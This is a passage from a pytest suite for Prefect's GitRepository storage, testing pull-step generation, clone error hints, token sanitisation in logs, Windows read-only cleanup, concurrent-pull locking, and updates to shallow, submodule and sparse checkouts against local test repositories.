            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": None,
                    "credentials": (
                        "{{ prefect.blocks.mockcredentials.test-credentials }}"
                    ),
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_with_submodules(self):
            repo = GitRepository(
                url="https://github.com/org/repo.git", include_submodules=True
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": None,
                    "include_submodules": True,
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_with_commit_sha(self):
            repo = GitRepository(
                url="https://github.com/org/repo.git", commit_sha="1234567890"
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": None,
                    "commit_sha": "1234567890",
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_with_unsaved_block_credentials(self):
            credentials = MockCredentials(username="testuser", access_token="testtoken")

            repo = GitRepository(
                url="https://github.com/org/repo.git", credentials=credentials
            )

            with pytest.raises(
                BlockNotSavedError,
                match="Could not generate block placeholder for unsaved block.",
            ):
                repo.to_pull_step()

        async def test_to_pull_step_with_secret_access_token(self):
            access_token = Secret(value="testtoken")
            await access_token.save("test-access-token")

            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"username": "testuser", "access_token": access_token},
            )

            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": None,
                    "credentials": {
                        "username": "testuser",
                        "access_token": "{{ prefect.blocks.secret.test-access-token }}",
                    },
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_with_unsaved_secret_access_token(self):
            access_token = Secret(value="testtoken")

            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"username": "testuser", "access_token": access_token},
            )

            with pytest.raises(
                BlockNotSavedError,
                match="Could not generate block placeholder for unsaved block.",
            ):
                repo.to_pull_step()

        def test_to_pull_step_with_plaintext(self):
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                credentials={"username": "testuser", "access_token": "testpassword"},
            )

            with pytest.raises(
                ValueError,
                match=(
                    "Please save your access token as a Secret block before converting"
                    " this storage object to a pull step."
                ),
            ):
                repo.to_pull_step()

        def test_to_pull_step_with_custom_name(self):
            """Test that custom name is included in pull step when it differs from default."""
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                branch="dev",
                name="my-custom-name",
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": "dev",
                    "clone_directory_name": "my-custom-name",
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_omits_name_when_matches_default(self):
            """Test that name is omitted from pull step when it matches the auto-generated default."""
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                branch="dev",
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": "dev",
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output
            assert (
                "clone_directory_name"
                not in result["prefect.deployments.steps.git_clone"]
            )

        def test_to_pull_step_with_slashed_branch_name(self):
            """Test that branch names with slashes are sanitized correctly in default name calculation."""
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                branch="feature/my-feature",
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": "feature/my-feature",
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output
            assert (
                "clone_directory_name"
                not in result["prefect.deployments.steps.git_clone"]
            )

        def test_to_pull_step_with_directories(self):
            """Test that directories parameter is included in pull step when specified."""
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                directories=["src", "tests"],
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": None,
                    "directories": ["src", "tests"],
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

        def test_to_pull_step_with_custom_name_and_directories(self):
            """Test that both custom name and directories are preserved in pull step."""
            repo = GitRepository(
                url="https://github.com/org/repo.git",
                branch="dev",
                name="my-custom-name",
                directories=["src"],
            )
            expected_output = {
                "prefect.deployments.steps.git_clone": {
                    "repository": "https://github.com/org/repo.git",
                    "branch": "dev",
                    "clone_directory_name": "my-custom-name",
                    "directories": ["src"],
                }
            }

            result = repo.to_pull_step()
            assert result == expected_output

    @pytest.mark.parametrize("has_commit", [True, False])
    async def test_clone_repo_with_commit_sha(
        self,
        mock_run_process: AsyncMock,
        monkeypatch: pytest.MonkeyPatch,
        has_commit: bool,
    ):
        # pretend the repo doesn't exist
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)
        monkeypatch.setattr(
            GitRepository, "_has_commit", AsyncMock(return_value=has_commit)
        )

        repo = GitRepository(
            url="https://github.com/org/repo.git", commit_sha="1234567890"
        )

        await repo.pull_code()

        # Only fetch the commit when the clone doesn't already contain it
        fetch_calls = (
            []
            if has_commit
            else [
                call(
                    ["git", "fetch", "origin", "1234567890"],
                    cwd=Path.cwd() / "repo",
                )
            ]
        )
        expected_calls = [
            call(
                [
                    "git",
                    "clone",
                    "https://github.com/org/repo.git",
                    "--filter=blob:none",
                    "--no-checkout",
                    str(Path.cwd() / "repo"),
                ]
            ),
            *fetch_calls,
            call(
                ["git", "checkout", "1234567890"],
                cwd=Path.cwd() / "repo",
            ),
        ]

        mock_run_process.assert_has_awaits(expected_calls)
        assert mock_run_process.await_args_list == expected_calls


class TestGitCloneErrorHints:
    """Tests for _get_git_clone_error_hint pattern matching."""

    @pytest.mark.parametrize(
        "stderr_text,expected_hint_fragment",
        [
            (
                b"fatal: Authentication failed for 'https://github.com/org/repo.git'",
                "credentials or access token",
            ),
            (
                b"fatal: repository 'https://github.com/org/repo.git' not found",
                "Verify the repository URL",
            ),
            (
                b"ERROR: Repository not found.",
                "Verify the repository URL",
            ),
            (
                b"fatal: Could not resolve host: github.com",
                "network connectivity",
            ),
            (
                b"fatal: unable to access: Connection refused",
                "network connectivity",
            ),
            (
                b"Permission denied (publickey).",
                "SSH key or token permissions",
            ),
            (
                b"fatal: destination path 'repo' already exists and is not an empty directory.",
                "stale working directory",
            ),
            (
                b"fatal: destination path '/some/path' already exists",
                "stale working directory",
            ),
        ],
    )
    def test_git_clone_error_hint_patterns(self, stderr_text, expected_hint_fragment):
        exc = subprocess.CalledProcessError(128, ["git", "clone"], stderr=stderr_text)
        hint = _get_git_clone_error_hint(exc)
        assert hint is not None
        assert expected_hint_fragment in hint

    def test_git_clone_error_hint_no_match(self):
        exc = subprocess.CalledProcessError(
            128, ["git", "clone"], stderr=b"some unknown error"
        )
        hint = _get_git_clone_error_hint(exc)
        assert hint is None

    def test_git_clone_error_hint_no_stderr(self):
        exc = subprocess.CalledProcessError(128, ["git", "clone"], stderr=None)
        hint = _get_git_clone_error_hint(exc)
        assert hint is None

    def test_git_clone_error_hint_string_stderr(self):
        exc = subprocess.CalledProcessError(
            128, ["git", "clone"], stderr="Authentication failed"
        )
        hint = _get_git_clone_error_hint(exc)
        assert hint is not None
        assert "credentials" in hint

    async def test_clone_repo_includes_hint_in_error(self, monkeypatch):
        """Integration test: _clone_repo includes the hint in the RuntimeError."""
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        async def mock_run_process_auth_fail(*args, **kwargs):
            raise subprocess.CalledProcessError(
                128,
                ["git", "clone"],
                stderr=b"fatal: Authentication failed for 'https://github.com/org/repo.git'",
            )

        monkeypatch.setattr(
            "prefect.runner.storage.run_process", mock_run_process_auth_fail
        )

        repo = GitRepository(url="https://github.com/org/repo.git")
        with pytest.raises(RuntimeError, match="credentials or access token"):
            await repo.pull_code()

    async def test_clone_repo_surfaces_stderr_when_no_hint_matches(self, monkeypatch):
        """When git's stderr doesn't match any known pattern, the raw (sanitized)
        stderr should appear in the RuntimeError so users don't have to
        monkey-patch Prefect to find out what actually went wrong.

        Regression for private-repo clone failures in GCP Cloud Run Jobs where
        users saw only `exit code 1.` with no further signal.
        """
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        stderr = (
            b"remote: Counting objects: 100% (1/1), done.\n"
            b"error: RPC failed; curl 92 HTTP/2 stream 5 was not closed cleanly\n"
            b"fatal: early EOF\n"
        )

        async def mock_run_process_transient(*args, **kwargs):
            raise subprocess.CalledProcessError(1, ["git", "clone"], stderr=stderr)

        monkeypatch.setattr(
            "prefect.runner.storage.run_process", mock_run_process_transient
        )

        repo = GitRepository(url="https://github.com/org/repo.git")
        with pytest.raises(RuntimeError) as exc_info:
            await repo.pull_code()

        message = str(exc_info.value)
        assert "exit code 1" in message
        assert "git stderr:" in message
        # The actionable final line should be visible to the user.
        assert "early EOF" in message

    @pytest.mark.parametrize(
        "branch, expected",
        [
            (
                "feature/x",
                "'https://github.com/org/repo.git' (branch 'feature/x') with",
            ),
            (None, "'https://github.com/org/repo.git' with"),
        ],
    )
    async def test_clone_repo_error_includes_branch_when_set(
        self, monkeypatch: pytest.MonkeyPatch, branch: str | None, expected: str
    ):
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        async def mock_run_process(*args, **kwargs):
            raise subprocess.CalledProcessError(128, ["git", "clone"], stderr=b"")

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)

        repo = GitRepository(url="https://github.com/org/repo.git", branch=branch)
        with pytest.raises(RuntimeError) as exc_info:
            await repo.pull_code()

        assert expected in str(exc_info.value)

    async def test_clone_repo_logs_sanitized_stderr_at_debug(self, monkeypatch, caplog):
        """Sanitized stderr should be emitted on the GitRepository debug logger
        even when credentials are present (so the exception chain is suppressed)."""
        import logging

        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        stderr = (
            b"fatal: unable to access "
            b"'https://ghp_SECRETTOKEN@github.com/org/repo.git/': HTTP/2 stream closed\n"
            b"remote: token ghp_SECRETTOKEN was rejected\n"
        )

        async def mock_run_process(*args, **kwargs):
            raise subprocess.CalledProcessError(1, ["git", "clone"], stderr=stderr)

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)

        # Embed credentials directly in the URL so exc_chain is suppressed.
        repo = GitRepository(url="https://ghp_SECRETTOKEN@github.com/org/repo.git")
        with caplog.at_level(
            logging.DEBUG, logger="prefect.runner.storage.git-repository.repo"
        ):
            with pytest.raises(RuntimeError) as exc_info:
                await repo.pull_code()

        assert "ghp_SECRETTOKEN" not in str(exc_info.value)
        debug_messages = [
            record.getMessage()
            for record in caplog.records
            if record.levelno == logging.DEBUG
            and "git clone failed" in record.getMessage()
        ]
        assert debug_messages, "expected a DEBUG log with sanitized git stderr"
        joined = "\n".join(debug_messages)
        assert "ghp_SECRETTOKEN" not in joined, "token must be sanitized"
        assert "github.com" in joined


class TestClearReadOnlyAttributes:
    """Tests for the Windows read-only object file workaround (issue #22446)."""

    def test_noop_on_non_windows(self, monkeypatch: pytest.MonkeyPatch, tmp_path: Path):
        monkeypatch.setattr("prefect.runner.storage.sys.platform", "linux")
        readonly_file = tmp_path / "pack-abc.idx"
        readonly_file.write_text("data")
        readonly_file.chmod(0o444)

        _clear_read_only_attributes(tmp_path)

        assert not (os.stat(readonly_file).st_mode & stat.S_IWRITE)

    def test_clears_readonly_on_windows(
        self, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ):
        monkeypatch.setattr("prefect.runner.storage.sys.platform", "win32")
        pack_dir = tmp_path / "objects" / "pack"
        pack_dir.mkdir(parents=True)
        readonly_file = pack_dir / "pack-abc.idx"
        readonly_file.write_text("data")
        readonly_file.chmod(0o444)

        _clear_read_only_attributes(tmp_path)

        assert os.stat(readonly_file).st_mode & stat.S_IWRITE

    def test_missing_path_is_noop(
        self, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ):
        monkeypatch.setattr("prefect.runner.storage.sys.platform", "win32")
        # Should not raise when the directory does not exist
        _clear_read_only_attributes(tmp_path / "does-not-exist")

    def test_rmtree_removes_read_only_files(
        self, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ):
        """The reclone fallback must be able to delete read-only git objects."""
        monkeypatch.setattr("prefect.runner.storage.sys.platform", "win32")
        destination = tmp_path / "repo"
        pack_dir = destination / ".git" / "objects" / "pack"
        pack_dir.mkdir(parents=True)
        readonly_file = pack_dir / "pack-abc.idx"
        readonly_file.write_text("data")
        readonly_file.chmod(0o444)

        _rmtree_including_read_only(destination)

        assert not destination.exists()


class TestGitRepositoryConcurrency:
    """Tests for file-based locking in GitRepository.pull_code()."""

    async def test_concurrent_pull_code_does_not_race(
        self, monkeypatch, tmp_path: Path
    ):
        """Two concurrent pull_code() calls to the same repo should not race."""

        clone_call_count = 0

        async def mock_run_process(cmd, **kwargs):
            nonlocal clone_call_count

            class Result:
                stdout = "https://github.com/org/repo.git".encode()

            if "clone" in cmd:
                clone_call_count += 1
                # Simulate a slow clone to widen the race window
                await asyncio.sleep(0.1)
            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        # Ensure git_dir.exists() returns False so both calls try to clone
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo1 = GitRepository(url="https://github.com/org/repo.git")
        repo1.set_base_path(tmp_path)
        repo2 = GitRepository(url="https://github.com/org/repo.git")
        repo2.set_base_path(tmp_path)

        await asyncio.gather(repo1.pull_code(), repo2.pull_code())

        # With locking, the clone should still be called twice (once per
        # sequential acquisition) but they should not overlap. The key
        # assertion is that no exception was raised from the race.
        assert clone_call_count == 2

    async def test_lock_file_created_adjacent_to_destination(
        self, monkeypatch, tmp_path: Path
    ):
        """The lock file should be created next to the destination directory."""

        async def mock_run_process(cmd, **kwargs):
            class Result:
                stdout = "https://github.com/org/repo.git".encode()

            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)
        monkeypatch.setattr("pathlib.Path.exists", lambda x: False)

        repo = GitRepository(url="https://github.com/org/repo.git")
        repo.set_base_path(tmp_path)

        mock_file_lock = MagicMock()
        mock_lock_instance = MagicMock()
        mock_lock_instance.aacquire = AsyncMock()
        mock_file_lock.return_value = mock_lock_instance
        monkeypatch.setattr("prefect.runner.storage.FileLock", mock_file_lock)

        await repo.pull_code()

        expected_lock_path = repo.destination.parent / (repo.destination.name + ".lock")
        mock_file_lock.assert_called_once_with(expected_lock_path)
        assert expected_lock_path.parent == tmp_path

    async def test_failed_clone_does_not_rmtree_while_locked(
        self, monkeypatch, tmp_path: Path
    ):
        """
        When a clone fails and rmtree is called, the lock should prevent
        concurrent processes from seeing a partially-removed directory.
        """
        rmtree_calls: list[float] = []

        def tracked_rmtree(path, *args, **kwargs):
            rmtree_calls.append(asyncio.get_event_loop().time())
            # Don't actually remove so we don't break the second caller
            return None

        monkeypatch.setattr("prefect.runner.storage.shutil.rmtree", tracked_rmtree)

        call_count = 0

        async def mock_run_process(cmd, **kwargs):
            nonlocal call_count

            class Result:
                stdout = "https://github.com/org/repo.git".encode()

            if "config" in cmd:
                return Result()
            if "fetch" in cmd:
                call_count += 1
                if call_count == 1:
                    raise subprocess.CalledProcessError(1, cmd)
                return Result()
            # clone calls succeed
            return Result()

        monkeypatch.setattr("prefect.runner.storage.run_process", mock_run_process)

        # Pretend the repo already exists so pull_code takes the pull path
        monkeypatch.setattr("pathlib.Path.exists", lambda x: ".git" in str(x))

        repo1 = GitRepository(url="https://github.com/org/repo.git")
        repo1.set_base_path(tmp_path)
        repo2 = GitRepository(url="https://github.com/org/repo.git")
        repo2.set_base_path(tmp_path)

        # Both calls should complete without FileNotFoundError
        await asyncio.gather(repo1.pull_code(), repo2.pull_code())

        # The first call should have triggered rmtree due to the failed fetch
        assert len(rmtree_calls) >= 1


def _git(*args: str, cwd: Path) -> str:
    return subprocess.run(
        ["git", *args], cwd=cwd, check=True, capture_output=True, text=True
    ).stdout.strip()


class _Upstream(NamedTuple):
    path: Path
    url: str
    sha_a: str
    sha_b: str


class TestGitRepositoryCommitSha:
    """Exercise `commit_sha` handling against a real local git repository."""

    @pytest.fixture
    def upstream(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> _Upstream:
        for var in ("AUTHOR", "COMMITTER"):
            monkeypatch.setenv(f"GIT_{var}_NAME", "test")
            monkeypatch.setenv(f"GIT_{var}_EMAIL", "test@example.com")

        path = tmp_path / "upstream"
        path.mkdir()
        _git("init", "-q", cwd=path)
        (path / "f.txt").write_text("A")
        _git("add", "f.txt", cwd=path)
        _git("commit", "-q", "-m", "A", cwd=path)
        sha_a = _git("rev-parse", "HEAD", cwd=path)
        (path / "f.txt").write_text("B")
        _git("commit", "-q", "-am", "B", cwd=path)
        sha_b = _git("rev-parse", "HEAD", cwd=path)
        return _Upstream(path=path, url=path.as_uri(), sha_a=sha_a, sha_b=sha_b)

    @pytest.fixture
    def base_path(self, tmp_path: Path) -> Path:
        base_path = tmp_path / "work"
        base_path.mkdir()
        return base_path

    async def _pull(
        self, url: str, base_path: Path, commit_sha: str | None = None
    ) -> GitRepository:
        repo = GitRepository(url=url, commit_sha=commit_sha, name="repo")
        repo.set_base_path(base_path)
        await repo.pull_code()
        return repo

    async def test_pull_code_checks_out_new_commit_in_existing_checkout(
        self, upstream: _Upstream, base_path: Path
    ):
        repo = await self._pull(upstream.url, base_path, upstream.sha_a)
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == upstream.sha_a
        assert (repo.destination / "f.txt").read_text() == "A"

        repo = await self._pull(upstream.url, base_path, upstream.sha_b)
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == upstream.sha_b
        assert (repo.destination / "f.txt").read_text() == "B"

    async def test_pull_code_checks_out_commit_on_other_branch_in_shallow_checkout(
        self, upstream: _Upstream, base_path: Path
    ):
        _git("checkout", "-q", "-b", "feature", cwd=upstream.path)
        (upstream.path / "f.txt").write_text("C")
        _git("commit", "-q", "-am", "C", cwd=upstream.path)
        sha_c = _git("rev-parse", "HEAD", cwd=upstream.path)
        _git("checkout", "-q", "-", cwd=upstream.path)

        repo = await self._pull(upstream.url, base_path)
        assert _git("rev-parse", "--is-shallow-repository", cwd=repo.destination) == (
            "true"
        )

        repo = await self._pull(upstream.url, base_path, sha_c)
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == sha_c
        assert (repo.destination / "f.txt").read_text() == "C"

    async def test_pull_code_clones_and_checks_out_short_sha(
        self, upstream: _Upstream, base_path: Path
    ):
        repo = await self._pull(upstream.url, base_path, upstream.sha_a[:7])
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == upstream.sha_a
        assert (repo.destination / "f.txt").read_text() == "A"

    async def test_pull_code_checks_out_local_commit_without_fetching(
        self, upstream: _Upstream, base_path: Path
    ):
        await self._pull(upstream.url, base_path, upstream.sha_a)
        await self._pull(upstream.url, base_path, upstream.sha_b)
        upstream.path.rename(upstream.path.with_name("unreachable"))

        repo = await self._pull(upstream.url, base_path, upstream.sha_a)
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == upstream.sha_a
        assert (repo.destination / "f.txt").read_text() == "A"

    @pytest.fixture
    def parent(
        self, upstream: _Upstream, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> _Upstream:
        """A repository with `upstream` as a submodule at A, then at B."""
        monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
        monkeypatch.setenv("GIT_CONFIG_KEY_0", "protocol.file.allow")
        monkeypatch.setenv("GIT_CONFIG_VALUE_0", "always")

        path = tmp_path / "parent"
        path.mkdir()
        _git("init", "-q", cwd=path)
        _git("submodule", "add", "-q", upstream.url, "sub", cwd=path)
        _git("-C", "sub", "checkout", "-q", upstream.sha_a, cwd=path)
        _git("add", "sub", cwd=path)
        _git("commit", "-q", "-m", "sub at A", cwd=path)
        sha_a = _git("rev-parse", "HEAD", cwd=path)
        _git("-C", "sub", "checkout", "-q", upstream.sha_b, cwd=path)
        _git("add", "sub", cwd=path)
        _git("commit", "-q", "-m", "sub at B", cwd=path)
        sha_b = _git("rev-parse", "HEAD", cwd=path)
        return _Upstream(path=path, url=path.as_uri(), sha_a=sha_a, sha_b=sha_b)

    async def _pull_with_submodules(
        self, parent: _Upstream, base_path: Path, commit_sha: str
    ) -> GitRepository:
        repo = GitRepository(
            url=parent.url,
            commit_sha=commit_sha,
            include_submodules=True,
            name="repo",
        )
        repo.set_base_path(base_path)
        await repo.pull_code()
        return repo

    async def test_pull_code_updates_submodules_when_commit_changes(
        self, parent: _Upstream, base_path: Path
    ):
        repo = await self._pull_with_submodules(parent, base_path, parent.sha_a)
        assert (repo.destination / "sub" / "f.txt").read_text() == "A"

        repo = await self._pull_with_submodules(parent, base_path, parent.sha_b)
        assert (repo.destination / "sub" / "f.txt").read_text() == "B"

    async def test_pull_code_retries_failed_submodule_update_for_current_commit(
        self, upstream: _Upstream, parent: _Upstream, base_path: Path
    ):
        unreachable = upstream.path.rename(upstream.path.with_name("unreachable"))
        with pytest.raises(RuntimeError, match="Failed to update submodules"):
            await self._pull_with_submodules(parent, base_path, parent.sha_a)
        unreachable.rename(upstream.path)

        repo = await self._pull_with_submodules(parent, base_path, parent.sha_a)
        assert _git("rev-parse", "HEAD", cwd=repo.destination) == parent.sha_a
        assert (repo.destination / "sub" / "f.txt").read_text() == "A"

    @pytest.mark.parametrize(
        "pick_sha, expected",
        [
            pytest.param(lambda up: up.sha_a, True, id="full-sha-of-head"),
            pytest.param(lambda up: up.sha_a[:7], True, id="short-sha-of-head"),
            pytest.param(lambda up: up.sha_b, False, id="other-commit"),
            pytest.param(lambda up: "f" * 40, False, id="nonexistent-sha"),
        ],
    )
    async def test_is_current_commit(
        self,
        upstream: _Upstream,
        base_path: Path,
        pick_sha: Callable[[_Upstream], str],
        expected: bool,
    ):
        await self._pull(upstream.url, base_path, upstream.sha_a)

        repo = GitRepository(
            url=upstream.url, commit_sha=pick_sha(upstream), name="repo"
        )
        repo.set_base_path(base_path)
        assert await repo.is_current_commit() is expected


class TestGitRepositoryUpdatesShallowClone:
    """
    Regression tests for #16241: updating an existing shallow clone must apply
    new remote commits in place, not delete and re-clone a directory that other
    runs may be using.
    """

    @pytest.fixture
    def remote(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
        # Keep the user's git config (pull.rebase, pull.ff, ...) out of the test
        monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
        monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
        for role in ("AUTHOR", "COMMITTER"):
            monkeypatch.setenv(f"GIT_{role}_NAME", "test")
            monkeypatch.setenv(f"GIT_{role}_EMAIL", "test@example.com")

        remote = tmp_path / "remote.git"
        work = tmp_path / "work"
        _git("init", "--bare", str(remote), cwd=tmp_path)
        _git("clone", str(remote), str(work), cwd=tmp_path)
        _git("symbolic-ref", "HEAD", "refs/heads/main", cwd=work)
        (work / "flow.py").write_text("VERSION = 1\n")
        _git("add", "flow.py", cwd=work)
        _git("commit", "-m", "v1", cwd=work)
        _git("push", "origin", "main", cwd=work)
        return remote

    @pytest.mark.parametrize("change", ["commit", "merge", "force-push"])
    async def test_pull_code_applies_new_remote_commit_in_place(
        self, remote: Path, tmp_path: Path, change: str
    ):
        repo = GitRepository(url=remote.as_uri(), branch="main")
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        # Stands in for a flow run that is using the checkout
        in_use = repo.destination / "in_use.txt"
        in_use.write_text("in use")

        work = tmp_path / "work"
        (work / "flow.py").write_text("VERSION = 2\n")
        if change == "commit":
            _git("commit", "-am", "v2", cwd=work)
            _git("push", "origin", "main", cwd=work)
        elif change == "merge":
            _git("checkout", "-b", "feature", cwd=work)
            _git("commit", "-am", "v2", cwd=work)
            _git("checkout", "main", cwd=work)
            _git("merge", "--no-ff", "feature", "-m", "merge feature", cwd=work)
            _git("push", "origin", "main", cwd=work)
        else:
            _git("commit", "-a", "--amend", "-m", "v2", cwd=work)
            _git("push", "--force", "origin", "main", cwd=work)

        await repo.pull_code()

        assert (repo.destination / "flow.py").read_text() == "VERSION = 2\n"
        assert in_use.exists(), "pull_code deleted and re-cloned the checkout"

    async def test_pull_code_keeps_local_changes_when_remote_is_unchanged(
        self, remote: Path, tmp_path: Path
    ):
        repo = GitRepository(url=remote.as_uri(), branch="main")
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        (repo.destination / "flow.py").write_text("VERSION = local\n")

        await repo.pull_code()

        assert (repo.destination / "flow.py").read_text() == "VERSION = local\n"

    async def test_pull_code_keeps_unrelated_local_changes_when_remote_advances(
        self, remote: Path, tmp_path: Path
    ):
        work = tmp_path / "work"
        (work / "other.py").write_text("OTHER = 1\n")
        _git("add", "other.py", cwd=work)
        _git("commit", "-m", "add other.py", cwd=work)
        _git("push", "origin", "main", cwd=work)
        repo = GitRepository(url=remote.as_uri(), branch="main")
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        (repo.destination / "other.py").write_text("OTHER = local\n")

        (work / "flow.py").write_text("VERSION = 2\n")
        _git("commit", "-am", "v2", cwd=work)
        _git("push", "origin", "main", cwd=work)
        await repo.pull_code()

        assert (repo.destination / "flow.py").read_text() == "VERSION = 2\n"
        assert (repo.destination / "other.py").read_text() == "OTHER = local\n"

    async def test_pull_code_re_clones_when_local_changes_would_be_overwritten(
        self, remote: Path, tmp_path: Path
    ):
        repo = GitRepository(url=remote.as_uri(), branch="main")
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        (repo.destination / "flow.py").write_text("VERSION = local\n")

        work = tmp_path / "work"
        (work / "flow.py").write_text("VERSION = 2\n")
        _git("commit", "-am", "v2", cwd=work)
        _git("push", "origin", "main", cwd=work)
        await repo.pull_code()

        # Same outcome as the `git pull` path: fall back to a fresh clone
        assert (repo.destination / "flow.py").read_text() == "VERSION = 2\n"

    async def test_pull_code_updates_submodules_in_place(
        self, remote: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        # git refuses file-based submodules unless explicitly allowed
        monkeypatch.setenv("GIT_CONFIG_COUNT", "1")
        monkeypatch.setenv("GIT_CONFIG_KEY_0", "protocol.file.allow")
        monkeypatch.setenv("GIT_CONFIG_VALUE_0", "always")

        sub_remote = tmp_path / "lib.git"
        sub_work = tmp_path / "lib-work"
        _git("init", "--bare", str(sub_remote), cwd=tmp_path)
        _git("clone", str(sub_remote), str(sub_work), cwd=tmp_path)
        _git("symbolic-ref", "HEAD", "refs/heads/main", cwd=sub_work)
        (sub_work / "lib.py").write_text("LIB = 1\n")
        _git("add", "lib.py", cwd=sub_work)
        _git("commit", "-m", "lib v1", cwd=sub_work)
        _git("push", "origin", "main", cwd=sub_work)

        work = tmp_path / "work"
        _git("submodule", "add", "-b", "main", str(sub_remote), "lib", cwd=work)
        _git("commit", "-m", "add lib submodule", cwd=work)
        _git("push", "origin", "main", cwd=work)

        repo = GitRepository(
            url=remote.as_uri(), branch="main", include_submodules=True
        )
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        assert (repo.destination / "lib" / "lib.py").read_text() == "LIB = 1\n"
        in_use = repo.destination / "in_use.txt"
        in_use.write_text("in use")

        (sub_work / "lib.py").write_text("LIB = 2\n")
        _git("commit", "-am", "lib v2", cwd=sub_work)
        _git("push", "origin", "main", cwd=sub_work)
        _git("submodule", "update", "--remote", "lib", cwd=work)
        _git("commit", "-am", "bump lib", cwd=work)
        _git("push", "origin", "main", cwd=work)

        await repo.pull_code()

        assert (repo.destination / "lib" / "lib.py").read_text() == "LIB = 2\n"
        assert in_use.exists(), "pull_code deleted and re-cloned the checkout"


class TestGitRepositorySparseCheckout:
    """
    An existing sparse checkout must follow the configured `directories`: a
    destination can be reused after a redeploy that changed the list, or by
    deployments with different `directories` sharing a working directory.
    """

    @pytest.fixture
    def remote(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
        monkeypatch.setenv("GIT_CONFIG_GLOBAL", os.devnull)
        monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
        for role in ("AUTHOR", "COMMITTER"):
            monkeypatch.setenv(f"GIT_{role}_NAME", "test")
            monkeypatch.setenv(f"GIT_{role}_EMAIL", "test@example.com")

        remote = tmp_path / "remote.git"
        work = tmp_path / "work"
        _git("init", "--bare", str(remote), cwd=tmp_path)
        _git("clone", str(remote), str(work), cwd=tmp_path)
        _git("symbolic-ref", "HEAD", "refs/heads/main", cwd=work)
        for directory in ("flows_a", "flows_b"):
            (work / directory).mkdir()
            (work / directory / "flow.py").write_text(f"NAME = {directory!r}\n")
        _git("add", ".", cwd=work)
        _git("commit", "-m", "v1", cwd=work)
        _git("push", "origin", "main", cwd=work)
        return remote

    async def _pull(
        self,
        remote: Path,
        tmp_path: Path,
        directories: list[str] | None,
        commit_sha: str | None = None,
    ) -> GitRepository:
        repo = GitRepository(
            url=remote.as_uri(),
            branch=None if commit_sha else "main",
            commit_sha=commit_sha,
            directories=directories,
        )
        repo.set_base_path(tmp_path / "storage")
        await repo.pull_code()
        return repo

    async def test_pull_code_checks_out_directories_added_to_existing_sparse_checkout(
        self, remote: Path, tmp_path: Path
    ):
        await self._pull(remote, tmp_path, ["flows_a"])

        repo = await self._pull(remote, tmp_path, ["flows_a", "flows_b"])

        assert (repo.destination / "flows_a" / "flow.py").exists()
        assert (repo.destination / "flows_b" / "flow.py").exists()

    async def test_pull_code_checks_out_directory_added_in_new_remote_commit(
        self, remote: Path, tmp_path: Path
    ):
        await self._pull(remote, tmp_path, ["flows_a"])
        work = tmp_path / "work"
        (work / "flows_c").mkdir()
        (work / "flows_c" / "flow.py").write_text("NAME = 'flows_c'\n")
        _git("add", ".", cwd=work)
        _git("commit", "-m", "add flows_c", cwd=work)
        _git("push", "origin", "main", cwd=work)
